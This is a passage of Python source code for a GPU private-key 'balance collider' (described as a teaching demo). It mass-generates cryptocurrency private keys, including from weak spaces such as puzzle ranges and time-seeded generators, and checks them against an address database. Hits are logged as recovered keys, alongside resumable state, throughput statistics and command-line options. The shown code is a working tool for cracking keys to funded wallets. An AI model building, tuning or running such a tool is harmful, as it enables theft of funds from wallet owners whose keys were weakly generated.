                state["per_method"].get(f"gpu_{space_name}", 0) + n_c

            if cnt:
                n_ret = min(cnt, MAX_HITS_PER_LAUNCH)
                buf = hits_gpu[:n_ret * 9].get().reshape(n_ret, 9)
                if cnt > MAX_HITS_PER_LAUNCH:
                    print(f"[WARN] hit count {cnt} exceeds return limit, only first {n_ret} processed")
                seen = set()
                for i in range(n_ret):
                    k = limbs_to_int(buf[i, :8])
                    cand = int(buf[i, 8])
                    if (k, cand) in seen:
                        continue
                    seen.add((k, cand))
                    extra = tag_hit(k, space_name, keys_list, tags, stride)
                    log_raw_hit(args.out, k, cand, space_name, extra)
                    print(f"[OK] GPU DB hit (pending recheck): k={k:064x} "
                          f"cand={CAND_NAMES.get(cand)} | {extra}")
                    session_hits += confirm_and_record(
                        k, cand, db_local, checker, recorder,
                        method=f"gpu_{space_name}", extra=extra)
                    state["hits"] += session_hits - state.pop("_hits_done", 0)
                    state["_hits_done"] = session_hits

            keys, space_name, keys_list, tags = next_batch
            now = time.time()
            if now - last_report >= args.report_interval:
                last_report = now
                state["total_keys"] += session_keys - state.pop("_saved_keys", 0)
                state["_saved_keys"] = session_keys
                state["seconds"] += now - seconds_mark
                seconds_mark = now
                state["space_cursors"] = sched.get_cursors(
                    (space_name, len(keys_list) if keys_list else 0))
                save_state(state, args.state)
                el = now - t_start
                rate = session_keys / el if el else 0
                print(f"[STATS] {session_keys:,} keys ({rate / 1e6:.2f} Mkeys/s, "
                      f"{rate * 3 / 1e6:.2f} Maddr-keys/s) | total {state['total_keys']:,}"
                      f" | valid hits {session_hits} | {el / 60:.1f} min", flush=True)
    except KeyboardInterrupt:
        print("\n[OK] Ctrl+C received, exiting...")
    finally:
        state["total_keys"] += session_keys - state.pop("_saved_keys", 0)
        state.pop("_hits_done", None)
        state["seconds"] += time.time() - seconds_mark
        state["space_cursors"] = sched.get_cursors(
            (space_name, len(keys_list) if keys_list else 0))
        save_state(state, args.state)
        db_local.close()

    el = time.time() - t_start
    mix = " ".join(f"{n}={c:,}" for n, c in sorted(space_counts.items()))
    print(f"[OK] space distribution (session): {mix}")
    print(f"[OK] summary: session {session_keys:,} keys"
          f" ({session_keys / max(el, 1) / 1e6:.2f} Mkeys/s)"
          f" | history total {state['total_keys']:,} | valid hits {state['hits']}"
          f" (see {args.out})")


# ----------------------------------------------------------------------
# 入口
# ----------------------------------------------------------------------
def main():
    disable_console_quickedit()
    ap = argparse.ArgumentParser(
        description="GPU 版随机私钥余额碰撞器（CuPy/NVRTC，教学演示）")
    ap.add_argument("--keys-per-launch", type=int, default=1 << 23,
                    help="每次 kernel launch 的候选私钥数（默认 8388608；"
                         "线程数 = 候选数 / stride）")
    ap.add_argument("--stride", type=int, default=128,
                    help="步进扫描长度 S：每线程随机起点 k0 后扫描 k0..k0+S-1"
                         "（默认 128，Montgomery 批量求逆摊销）")
    ap.add_argument("--out", default="gpu_hunt_hits.csv", help="命中记录 CSV 文件")
    ap.add_argument("--state", default="gpu_hunt_state.json", help="断点续跑状态文件")
    ap.add_argument("--data-dir", default=DATA_DIR, help="keyhunt 地址库目录")
    ap.add_argument("--report-interval", type=float, default=10,
                    help="统计打印间隔秒数（默认 10）")
    ap.add_argument("--limit", type=int, default=0,
                    help="本会话生成 N 个密钥后停止（默认 0=无限）")
    ap.add_argument("--spaces", default="",
                    help="密钥空间混合，如 'uniform:40,puzzle:20,time_mt:15'；"
                         "'--spaces uniform' 单空间；默认全部空间按内置权重混合")
    ap.add_argument("--spaces-file", default="",
                    help="自定义私钥字典文件（hex 每行一个），启用 file 空间")
    ap.add_argument("--selftest", action="store_true", help="离线自检（不联网）")
    ap.add_argument("--bench", action="store_true", help="基准模式：纯生成不查库")
    ap.add_argument("--bench-db", action="store_true",
                    help="基准模式加载真实地址库，测全流程（含 GPU 查库）")
    ap.add_argument("--bench-seconds", type=float, default=20,
                    help="基准模式计时秒数（默认 20）")
    args = ap.parse_args()

    if args.selftest:
        selftest(args)
    elif args.bench:
        bench(args)
    else:
        run_hunt(args)


if __name__ == "__main__":
    main()
